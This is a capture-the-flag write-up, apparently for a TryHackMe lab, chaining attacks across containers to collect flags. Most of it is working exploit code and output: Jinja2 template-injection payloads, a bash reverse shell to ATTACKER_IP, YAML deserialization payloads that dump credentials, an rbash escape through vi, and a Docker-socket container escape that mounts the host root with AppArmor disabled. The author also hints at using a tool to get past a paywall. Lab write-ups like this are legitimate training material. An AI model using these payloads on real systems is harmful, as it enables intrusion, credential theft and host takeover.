cat /tmp/ports.txt | xargs -P20 -I{} sh -c 'b=$(curl -s -m4 "http://$TARGET:{}/"); [ -z "$b" ] && exit; h=$(printf "%s" "$b" | md5sum | cut -c1-8); t=$(printf "%s" "$b" | grep -oiE "<title>[^<]*"); echo "{} $h $t"' | sort -k2,2
```
---

but I did not know this at the time and was in deep despair after spending over 8 hours on enumeration of the few tens of top 1000 ports...

I won't lie, after seeing this I might've looked for writeups and might've found just 1. It might've been a paid article, and I might've found a tool that can bypass that. Or it also might've not even happened at all.  
(if you don't agree with my choice, be my guest and do an nmap -sC -sV scan on almost 300 ports, where most are decoys and the scan of 30 ports took 1500 seconds. that would be 50* almost 300 = almost 15000 seconds = more than 4hrs which I don't have)

a lot of mights, but anyways I got myself a little hint: port 5723, not much else was really disclosed yet and this was basically the only hint I took.

http://aoc:5723/

❄ Cypher Relay — Operator Portal

Stream status: NOMINAL. Ingest nodes reporting to the collector.
Look up a node's last check-in: [search box]


source code shows this:  
><!-- ingest pipeline runs drop -> collector -> builder. config: /etc/relay/pipeline.conf -->

it took me less than 5 minutes to find insecure input handling

when I put `{{3+3}}`, it actually returned this:

>Last check-in for node **6**: no record found.

the requests have to be url encoded

we will use submachine gun.... or smg curl for this

PoC: `curl -s -m 2 -G --data-urlencode 'node={{7*7}}' 'http://aoc:5723/status'` - returns ...<b>49</b>...

the app seems to use python web + jinja2 template engine. 

injection template: `node={{ cycler.__init__.__globals__.os.popen("<INJECTED_BASH_COMMAND>").read() }}`

we will read the file first

`curl -s -m 2 -G --data-urlencode 'node={{ cycler.__init__.__globals__.os.popen("cat /etc/relay/pipeline.conf").read() }}' 'http://aoc:5723/status'`

I crave privilege. revshell time!!

`curl -s -m 5 -G --data-urlencode 'node={{ cycler.__init__.__globals__.os.popen("bash -c \"bash -i >& /dev/tcp/ATTACKER_IP/7777 0>&1\"").read() }}' 'http://aoc:5723/status'`

### i am root! (just a small root, but root)

```sh
root@0f11fdee1bd9:/app# id
id
uid=0(root) gid=0(root) groups=0(root)
```

we got flag 1

VERY NICE

upgrade: python3 -c "import pty;pty.spawn('/bin/bash')" -> ctrl + z -> stty raw -echo;fg

`cat app.py`

lol... cheeky sneaky basterds

```
Cypher Relay — Operator Portal (Hop 1 foothold).

Public web face of the relay. The node look-up reflects user input through
render_template_string -> Server-Side Template Injection -> RCE in this
container. The container itself holds only position: a pipeline config naming
the internal ingest services, and network reach to them.
"""
from flask import Flask, request, render_template_string
from werkzeug.serving import WSGIRequestHandler

# Camouflage: advertise a famously-vulnerable Apache so the portal blends with
# the decoy field AND the "obvious" CVE (2.4.49 path traversal) is a red herring.
# The real bug here is the SSTI, not anything the banner implies.
WSGIRequestHandler.server_version = "Apache/2.4.49 (Unix)"
WSGIRequestHandler.sys_version = ""

app = Flask(__name__)


# --- anti-automation lure (reverse prompt-injection; CONTENT-NEUTRAL hook) -----
# Woven into responses AFTER render_template_string has already run, so the lure
# bytes never pass through Jinja (the SSTI stays exactly as-is and the flag is
# still returned ahead of the comment). The phrases live only in /app/lures.txt
# (operator-controlled); empty/absent -> complete no-op.
...
```

```bash
hostname -i
172.18.0.10

cat /etc/hosts
172.18.0.10     0f11fdee1bd9

cat /etc/resolv.conf

nameserver 127.0.0.11
search eu-central-1.compute.internal
options edns0 trust-ad ndots:0

# Based on host file: '/etc/resolv.conf' (internal resolver)
# ExtServers: [host(127.0.0.53)]
# Overrides: []
# Option ndots from: internal
```

`cat /etc/relay/pipeline.conf`  
Cypher Stream ingest pipeline  
[ingest]  
drop    = dropbox:21   ; anonymous FTP, villager telemetry  
collect = collector      ; normalises drops into /ingest/normalized  
build   = builder        ; compiles manifests from normalized/manifests  


`getent hosts dropbox collector builder`  
172.18.0.5      dropbox  
172.18.0.2      collector  
172.18.0.7      builder

where is redis though?

we basically only have python, so get your favourite AI ready...

```py
python3 - <<'EOF'
import socket
def r(ip, cmd, port=6379):
    s = socket.socket(); s.settimeout(3)
    try:
        s.connect((ip, port))
        s.sendall((cmd + "\r\n").encode())
        data = s.recv(4096); s.close()
        return data
    except Exception as e:
        return f"ERR {e}"

for ip in ["172.18.0.9", "172.18.0.8", "172.18.0.6", "172.18.0.4", "172.18.0.3"]:
    print(f"--- {ip} ---")
    print(r(ip, "PING"))
    print(r(ip, "KEYS *"))
EOF
```

the only one we get response from is 172.18.0.4, so we use the keys we gained and ask it.

```py
python3 - <<'EOF'
import socket
def r(ip, cmd, port=6379):
    s = socket.socket(); s.settimeout(3)
    try:
        s.connect((ip, port))
        s.sendall((cmd + "\r\n").encode())
        data = s.recv(4096); s.close()
        return data
    except Exception as e:
        return f"ERR {e}"
ip = "172.18.0.4"
print(r(ip, "GET cypher:note"))
print(r(ip, "GET cypher:side_flag"))
```

we got flag 6

now combining the pipeline.conf and getent info, we have:

| IP Address | Hostname | Service | Description |
|------------|----------|---------|-------------|
| 172.18.0.5 | dropbox | drop | dropbox:21 ; anonymous FTP, villager telemetry |
| 172.18.0.2 | collector | collect | collector ; normalises drops into /ingest/normalized |
| 172.18.0.7 | builder | build | builder ; compiles manifests from normalized/manifests |

### JWT forgery

I'll just put it here to say this. I don't think this is a possible route

```
python3 p.py
/usr/lib/python3/dist-packages/jwt/api_jwt.py:149: InsecureKeyLengthWarning: The HMAC key is 28 bytes long, which is below the minimum recommended length of 32 bytes for SHA256. See RFC 7518 Section 3.2.
  return self._jws.encode(
{'sub': 'admin', 'role': 'admin'} -> 401 {"authenticated":false}

{'username': 'admin', 'role': 'admin'} -> 401 {"authenticated":false}

{'user': 'frost', 'role': 'admin'} -> 401 {"authenticated":false}

{'user': 'operator', 'role': 'operator'} -> 401 {"authenticated":false}

{'user': 'admin', 'role': 'admin', 'exp': 9999999999} -> 401 {"authenticated":false}

{'sub': 'frost', 'role': 'admin', 'iat': 1700000000, 'exp': 9999999999} -> 401 {"authenticated":false}
```
...

### FTP madness

we will continue with the dropbox service, as FTP is most straightforward

there is [ftplib](https://docs.python.org/3/library/ftplib.html) in python...

```py
python3 - <<'EOF'
from ftplib import FTP
ftp = FTP(); ftp.connect("172.18.0.5", 21, timeout=5)
ftp.login("anonymous", "anonymous")
ftp.retrlines("LIST")
EOF
```
drwxr-xr-x   2 root     root         4096 Nov 05 13:11 processed  
-rw-r--r--   1 root     root          242 Nov 05 13:11 sample-telemetry.log


lets get the sample

```py
python3 - <<'EOF'
from ftplib import FTP
ftp = FTP(); ftp.connect("172.18.0.5", 21, timeout=5)
ftp.login("anonymous", "anonymous")
ftp.retrlines("RETR sample-telemetry.log")
EOF
```


|timestamp	   |source	|	message			|
|------------------|-------------|------------------------------|
| 2024-03-11T09:14:02|creekside_inn|heartbeat ok; queue depth 3 |
| 2024-03-11T09:14:08|millpond_house|telemetry batch accepted   |
| 2024-03-11T09:14:15|ridge_cottage|node online; firmware 2.1.4 | 
| 2024-03-11T09:14:21|hollow_farmstead|stream sync complete     |

so this "source" is important

we also look at the directory and grab a receipt file from there

```bash
python3 - <<'EOF'
> from ftplib import FTP
> from io import BytesIO
> ftp = FTP(); ftp.connect("172.18.0.5", 21, timeout=5)
> ftp.login("anonymous", "anonymous")
> ftp.cwd("processed")
> buf = BytesIO()
> ftp.retrbinary("RETR sample-telemetry.log.receipt", buf.write)
> print(buf.getvalue().decode())
> EOF
[collector] 2026-12-17T12:15:17Z  source_log=sample-telemetry.log
  lines read: 4 ; records normalized: 4
  -> filed record under: creekside_inn
  -> filed record under: millpond_house
  -> filed record under: ridge_cottage
  -> filed record under: hollow_farmstead
```

we will try to upload a test log and the download the receipt:

```py
python3 - <<'EOF'
from ftplib import FTP
from io import BytesIO
ftp = FTP(); ftp.connect("172.18.0.5", 21, timeout=5)
ftp.login("anonymous", "anonymous")

log = b"""2024-03-11T09:14:02|sq6_newbranch/child|heartbeat ok
2024-03-11T09:14:02|manifests/child|heartbeat ok
2024-03-11T09:14:02|manifests/evil.yml|heartbeat ok
2024-03-11T09:14:02|../manifests/evil.yml|heartbeat ok
2024-03-11T09:14:02|../../ingest/normalized/manifests/evil.yml|heartbeat ok
"""
ftp.storbinary("STOR traversal-test.log", BytesIO(log))
print("uploaded")
EOF

# wait 5s and send this:

python3 - <<'EOF'
from ftplib import FTP
from io import BytesIO
ftp = FTP(); ftp.connect("172.18.0.5", 21, timeout=5)
ftp.login("anonymous", "anonymous")
ftp.cwd("processed")
ftp.retrlines("LIST")
buf = BytesIO()
ftp.retrbinary("RETR traversal-test.log.receipt", buf.write)
print(buf.getvalue().decode())
EOF
```

```text
-rw-r--r--   1 root     root           63 Dec 17 14:12 **evil.yml.build**
-rw-r--r--   1 root     root          266 Dec 17 12:15 sample-telemetry.log.receipt
-rw-r--r--   1 root     root          349 Dec 17 14:11 traversal-test.log.receipt
[collector] 2026-12-17T14:11:58Z  source_log=traversal-test.log
  lines read: 5 ; records normalized: 5
  -> filed record under: sq6_newbranch/child
  -> filed record under: manifests/child
  -> filed record under: manifests/evil.yml
  -> filed record under: ../manifests/evil.yml
  -> filed record under: ../../ingest/normalized/manifests/evil.yml
```

**what is important here:** 

evil.yml was processed (builder wrote evil.yml.build to the processed folder)

**what this means:**

if it actually got processed with no errors, we can make a yaml payload and win big

so, we have to check what builder did with it before we get happy

---
interjection
---

the internal IPs switch with every new machine instance, so try not to be confused please...

reusable find redis script:
```
python3 - <<'EOF'
import socket
for i in range(1, 30):
    ip = f"172.18.0.{i}"
    s = socket.socket(); s.settimeout(0.3)
    try:
        s.connect((ip, 6379))
        s.sendall(b"PING\r\n")
        if b"PONG" in s.recv(100):
            print(f"REDIS={ip}")
    except: pass
    s.close()
EOF
```
for our new instance, REDIS=172.18.0.6


From here on, all commands use shell variables:
- `$DROPBOX` = `getent hosts dropbox`
- `$COLLECTOR` = `getent hosts collector`
- `$BUILDER` = `getent hosts builder`
- `$REDIS` = from scan above

| Hostname| Before     | After      |
|---------|------------|------------|
| dropbox | 172.18.0.5 | 172.18.0.7 |
| collector | 172.18.0.2 | 172.18.0.5 |
| builder | 172.18.0.7 | 172.18.0.4 |

```bash
export DROPBOX=$(getent hosts dropbox | awk '{print $1}')
export COLLECTOR=$(getent hosts collector | awk '{print $1}')
export BUILDER=$(getent hosts builder | awk '{print $1}')
export PORTAL=$(hostname -i)
export REDIS=172.18.0.6 #from the scan above
```

we will upload again, just change this

put `import os` at the start

old  
ftp = FTP(); ftp.connect("172.18.0.5", 21, timeout=5)

new  
ftp = FTP(); ftp.connect(os.environ["DROPBOX"], 21, timeout=5)

now we check whether it was processed ok, or if there's errors...

```
python3 - <<EOF
from ftplib import FTP
from io import BytesIO
import os
ftp = FTP(); ftp.connect(os.environ["DROPBOX"], 21, timeout=5)
ftp.login("anonymous", "anonymous")
ftp.cwd("processed")
buf = BytesIO()

# the only important line:
ftp.retrbinary("RETR evil.yml.build", buf.write)

print(buf.getvalue().decode())
EOF
```

>[builder] 2026-12-18T09:31:01Z  manifest=evil.yml  compiled=ok

this means it successfully reads our data  
lets try putting a payload in as pwn.yml



message = "!!python/object/apply:os.system [\"id > /tmp/pwned\"]"

retrieved:

```
-rw-r--r--   1 root     root           63 Dec 18 09:31 evil.yml.build
-rw-r--r--   1 root     root          161 Dec 18 09:37 pwn1.log.receipt
-rw-r--r--   1 root     root          266 Dec 18 09:14 sample-telemetry.log.receipt
-rw-r--r--   1 root     root          349 Dec 18 09:31 traversal-test.log.receipt
```

there is no pwn.yml.build, sadly

```
python3 - <<EOF
from ftplib import FTP
from io import BytesIO
import os
ftp = FTP(); ftp.connect(os.environ["DROPBOX"], 21, timeout=5)
ftp.login("anonymous", "anonymous")
ftp.cwd("processed")
buf = BytesIO()

# the only important line:
ftp.retrbinary("RETR pwn1.log.receipt", buf.write)

print(buf.getvalue().decode())
EOF
```
```
[collector] 2026-12-18T09:37:21Z  source_log=pwn1.log  
  lines read: 1 ; records normalized: 1  
  -> filed record under: ../../ingest/normalized/manifests/pwn.yml
```

what this means
 - collecter wrote a record
 - builder did not process it

I tried another payload and also just got a receipt

```
[collector] 2026-12-18T09:47:25Z  source_log=pwn-simple.log
  lines read: 1 ; records normalized: 1
  -> filed record under: ../../ingest/normalized/manifests/pwn-simple.yml
```

I tried maybe 10 more payloads and looked at whether <payload_name>.yml.build showed in processed. None did. Also tried if builder parses JSON - no.

listing processed

```
python3 - <<EOF
from ftplib import FTP
import os
ftp = FTP(); ftp.connect(os.environ["DROPBOX"], 21, timeout=5)
ftp.login("anonymous", "anonymous")
ftp.cwd("processed")
ftp.retrlines("LIST")
EOF
```

I know there has to be something here, but it's so far...

I told deepseek to seek deep, as I had no ideas left.

all yaml payloads get "normalized" logs of the same size...

```
=== test1.log.receipt ===
[collector] 2026-12-19T08:44:51Z  source_log=test1.log
  lines read: 1 ; records normalized: 1
  -> filed record under: ../../ingest/normalized/manifests/ts-invalid.yml

=== test2.log.receipt ===
[collector] 2026-12-19T08:44:51Z  source_log=test2.log
  lines read: 1 ; records normalized: 1
  -> filed record under: ../../ingest/normalized/manifests/ts-rce.yml

=== test3.log.receipt ===
[collector] 2026-12-19T08:44:51Z  source_log=test3.log
  lines read: 1 ; records normalized: 1
  -> filed record under: ../../ingest/normalized/manifests/ts-lfi.yml
```

a little sample of what me and deepseek have tried (everything failed to build except the first one)


| # | Test | Source | Message | Receipt | .build |
|---:|---|---|---|---|---|
| 1 | evil.yml | ../../ingest/normalized/manifests/evil.yml | heartbeat ok | ✅ | ✅ compiled=ok |
| 2 | evil2.yml | manifests/evil2.yml (without traversal) | heartbeat ok | ✅ | ❌ |
| 3 | pwn.yml | ../../.../pwn.yml | !!python/object/apply:os.system ["id"] | ✅ | ❌ |
| 4 | pwn-simple.yml | ../../.../pwn-simple.yml | !!python/object/apply:os.system ["echo PWNED > /tmp/pwned"] | ✅ | ❌ |
| 5 | inj1.yml | ../../.../inj1.yml | service: telemetry | ✅ | ❌ |
| 6 | inj3.yml | ../../.../inj3.yml | {"service":"telemetry"} | ✅ | ❌ |
| 7 | t1–t10.yml | ../../.../t*.yml | 10 different !!python/* tags | ✅ | ❌ |
| 8 | c1–c6.yml | ../../.../c*.yml | 6 custom tags (!cmd, !exec, …) | ✅ | ❌ |
| 9 | rev.yml | ../../.../rev.yml | !!python/object/apply:os.system ["bash -c … /dev/tcp/<ATTACKER_IP>/7777"] | ✅ | ❌, no revshell |
| 10 | e1–e5.yml | ../../.../e*.yml | os.system("cat /flag > /processed/flag.txt") etc. | ✅ | ❌, no files in processed/ |
| 11 | test1.log | ../../.../ts-invalid.yml | timestamp not-a-timestamp | ✅ | ❌ |
| 12 | test2.log | ../../.../ts-rce.yml | timestamp !!python/object/apply:os.system ["id"] | ✅ | ❌ |
| 13 | test5.log | ../../.../ml-svc.yml | multi-line message | ✅ (lines read: 3; records normalized: 1) | ❌ |
| 14 | test6.log | ../../.../ml-esc.yml | `escaped \n in message` | ✅ | ❌ |


```
python3 - <<'PYEOF'
import os
from ftplib import FTP
from io import BytesIO

DROPBOX = os.environ["DROPBOX"]
# direct write to status dir, which maps on processed/
cmd = 'cp /opt/build/flag.txt /ingest/normalized/status/F2FLAG 2>/dev/null; cat /opt/build/flag.txt > /ingest/normalized/status/F2FLAG 2>/dev/null; ls /opt/build/ > /ingest/normalized/status/ls.txt 2>/dev/null'
payload = f'!!python/object/apply:os.system ["{cmd}"]'
log = f"2026-01-01T00:00:00Z|../manifests/pwn3.yml|{payload}\n"

ftp = FTP(); ftp.connect(DROPBOX, 21, timeout=5)
ftp.login("anonymous", "anonymous")
ftp.storbinary("STOR pwn3.log", BytesIO(log.encode()))
print("uploaded")
ftp.quit()
PYEOF
```

```
python3 - <<'PYEOF'
import os
from ftplib import FTP
from io import BytesIO
ftp = FTP(); ftp.connect(os.environ["DROPBOX"], 21, timeout=5)
ftp.login("anonymous", "anonymous")
ftp.cwd("processed")
ftp.retrlines("LIST")
for f in ["F2FLAG", "ls.txt", "pwn3.yml.build"]:
    try:
        buf = BytesIO()
        ftp.retrbinary(f"RETR {f}", buf.write)
        print(f"=== {f} ===")
        print(buf.getvalue().decode(errors="replace"))
    except Exception as e:
        print(f"=== {f} === NOT FOUND")
ftp.quit()
PYEOF
```

I cannot believe it...

```
=== F2FLAG ===
THM{FLAG2}

=== ls.txt ===
flag.txt

=== pwn3.yml.build ===
[builder] 2026-12-19T14:37:47Z  manifest=pwn3.yml  compiled=ok

root@0f11fdee1bd9:/app# 
```

let's look at their env for possible creds

```
python3 - <<'PYEOF'
import os
from ftplib import FTP
from io import BytesIO

DROPBOX = os.environ["DROPBOX"]
cmd = 'env > /ingest/normalized/status/env.txt 2>/dev/null'
payload = f'!!python/object/apply:os.system ["{cmd}"]'
log = f"2026-01-01T00:00:00Z|../manifests/env-pwn.yml|{payload}\n"

ftp = FTP(); ftp.connect(DROPBOX, 21, timeout=5)
ftp.login("anonymous", "anonymous")
ftp.storbinary("STOR env-pwn.log", BytesIO(log.encode()))
print("uploaded")
ftp.quit()
PYEOF
```

RETR...

```
PYEOF
RELAY_DEPLOY_PASS=CypherStream2026!
HOSTNAME=ac9f10e54506
HOME=/root
GPG_KEY=7169605F62C751356D054A26A821E680E5FA6305
RELAY_DEPLOY_HOST=gate
RELAY_DEPLOY_USER=relay
PYTHON_SHA256=b5796915dc45ff745cfb4e990a7e7c93d6f546328a102ce31448d69ebc37575c
PATH=/usr/local/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
LANG=C.UTF-8
PYTHON_VERSION=3.12.16
PWD=/app
```

we log in to ssh

### SSH

`ssh -p 4117 relay@aoc`

it is rbash, very restricted

`ls bin`  
cat     echo    id      ls      pwd     vi      whoami

we have to exploit `vi` then...

we finally escape to normal shell through `vi` with

```
:set shell=/bin/bash
:shell
```

found some interesting programs...

```
/usr/local/bin/relay-token
/usr/local/bin/relay-shell
```

relay token gives us flag 3

we wanna do some lateral movement though, but we have pretty much just cat to do stuff with...

`cat /proc/net/fib_trie` (we would love to grep, but are forced to read)

```
...
+-- 172.18.0.0/16 2 0 2
           +-- 172.18.0.0/28 2 0 2
              |-- 172.18.0.0
                 /16 link UNICAST
              |-- 172.18.0.11
                 /32 host LOCAL
           |-- 172.18.255.255
              /32 link BROADCAST
        +-- 172.20.0.0/16 2 0 2
           +-- 172.20.0.0/30 2 0 2
              |-- 172.20.0.0
                 /16 link UNICAST
              |-- 172.20.0.3
                 /32 host LOCAL
           |-- 172.20.255.255
              /32 link BROADCAST
...
```

we see the 172.18.0.11 net we know (portal, dropbox, collector, builder)

we also see 172.20.0.3 - another network


we found runner on 172.20.0.2:8000 by manually looking through .1, .2, .3, .4 with this command (changed for the respective IP)

```
exec 3<>/dev/tcp/172.20.0.2/8000
printf 'GET / HTTP/1.1\r\nHost: 172.20.0.2\r\nConnection: close\r\n\r\n' >&3
while IFS= read -r line <&3; do printf '%s\n' "$line"; done
exec 3>&-
```


flag4:

```
CMD='cat /host/root/host_root.flag; id'
exec 3<>/dev/tcp/172.20.0.2/8000
printf 'POST /deploy HTTP/1.0\r\nHost: 172.20.0.2\r\nContent-Length: %d\r\n\r\n%s' "${#CMD}" "$CMD" >&3
while IFS= read -r line <&3; do printf '%s\n' "$line"; done
exec 3>&-
```

we also see it is ran as root (via the id)

let's try to find about the docker running there



# flag 5

The deploy runner executes commands as root with the host filesystem
mounted at `/host` (flag 4 proved this)

Even as root inside the sandbox, `/host/opt/relay/vault/flag.txt` is protected by
AppArmor. Root in a container is not root on the host

the most standard escape is the **docket socket** - we will ask it to start a new container with no AppArmor.

We can then read the flag from that container..

so let's find the docker socket that will allow us in.

```
ls -la /var/run/docker.sock
ls -la /run/docker.sock
ls -la /host/var/run/docker.sock
ls -la /host/run/docker.sock
```

we have find on runner, so just find it

```
CMD='find /host -name "*.sock" 2>/dev/null; find / -name "*.sock" 2>/dev/null'
exec 3<>/dev/tcp/172.20.0.2/8000
printf 'POST /deploy HTTP/1.0\r\nHost: 172.20.0.2\r\nContent-Length: %d\r\n\r\n%s' "${#CMD}" "$CMD" >&3
while IFS= read -r line <&3; do printf '%s\n' "$line"; done
exec 3>&-
```

```
/host/run/docker.sock
/host/run/irqbalance/irqbalance409.sock
/host/run/containerd/containerd.sock
/host/run/docker/extensions/callback.sock
/host/run/docker/metrics.sock
/host/run/docker/libnetwork/49fe843203e5.sock
/host/var/lib/docker/rootfs/overlayfs/f5a739305b6ef6cb60e9bb44946aa57a582f0b9ad7d2fa95f38f92c57bf1335b/run/docker.sock
/host/var/lib/containerd/io.containerd.snapshotter.v1.overlayfs/snapshots/577/fs/run/docker.sock
```

of these the only docker.sock are

```
/host/run/docker.sock
/host/var/lib/docker/rootfs/overlayfs/f5a739305b6ef6cb60e9bb44946aa57a582f0b9ad7d2fa95f38f92c57bf1335b/run/docker.sock
/host/var/lib/containerd/io.containerd.snapshotter.v1.overlayfs/snapshots/577/fs/run/docker.sock
```

I had trouble checking though...

this command clearly shows that the docker binary exists:



```
CMD='ls -la /host/usr/bin/docker 2>&1; file /host/usr/bin/docker 2>&1; readlink -f /host/usr/bin/docker 2>&1'
exec 3<>/dev/tcp/172.20.0.2/8000
printf 'POST /deploy HTTP/1.0\r\nHost: 172.20.0.2\r\nContent-Length: %d\r\n\r\n%s' "${#CMD}" "$CMD" >&3
while IFS= read -r line <&3; do printf '%s\n' "$line"; done
exec 3>&-
```

-rwxr-xr-x    1 root     root      47354063 Oct 20 19:40 /host/usr/bin/docker  
/host/usr/bin/docker


but direct run with a standard payload was not possible...

>CMD='/host/usr/bin/docker -H unix:///host/run/docker.sock ps 2>&1'  
(said "not found")

The correct one is the only standard path one (/host/run/docker.sock)

this command shows us all the containers of this challenge

```
CMD='/host/lib/x86_64-linux-gnu/ld-linux-x86-64.so.2 --library-path /host/lib/x86_64-linux-gnu:/host/usr/lib/x86_64-linux-gnu /host/usr/bin/docker -H unix:///host/run/docker.sock ps 2>&1'
exec 3<>/dev/tcp/172.20.0.2/8000
printf 'POST /deploy HTTP/1.0\r\nHost: 172.20.0.2\r\nContent-Length: %d\r\n\r\n%s' "${#CMD}" "$CMD" >&3
while IFS= read -r line <&3; do printf '%s\n' "$line"; done
exec 3>&-
```

the final exploit:

With the Docker socket reachable, we ask the daemon to start a new
container with:
 - `--security-opt apparmor=unconfined` — no AppArmor profile, so the
    vault is readable
 - `-v /:/rootfs` — mount the host root into the new container
 - `alpine:3.20` — a small image
 - `cat /rootfs/opt/relay/vault/flag.txt` — read the vault


```
CMD='chroot /host /usr/bin/docker -H unix:///run/docker.sock run --rm --security-opt apparmor=unconfined -v /:/rootfs alpine:3.20 cat /rootfs/opt/relay/vault/flag.txt 2>&1'
exec 3<>/dev/tcp/172.20.0.2/8000
printf 'POST /deploy HTTP/1.0\r\nHost: 172.20.0.2\r\nContent-Length: %d\r\n\r\n%s' "${#CMD}" "$CMD" >&3
while IFS= read -r line <&3; do printf '%s\n' "$line"; done
exec 3>&-
```

if we repeat the command for showing all running containers, we can triumphantly see our own at the top:

| CONTAINER ID | IMAGE | COMMAND | CREATED | STATUS | NAMES |
|---|---|---|---|---|---|
| `8742739891ad` | `alpine:3.20` | `sh -c '/host/lib/x8…` | Less than a second ago | Up Less than a second | — |

# Final words

no words.
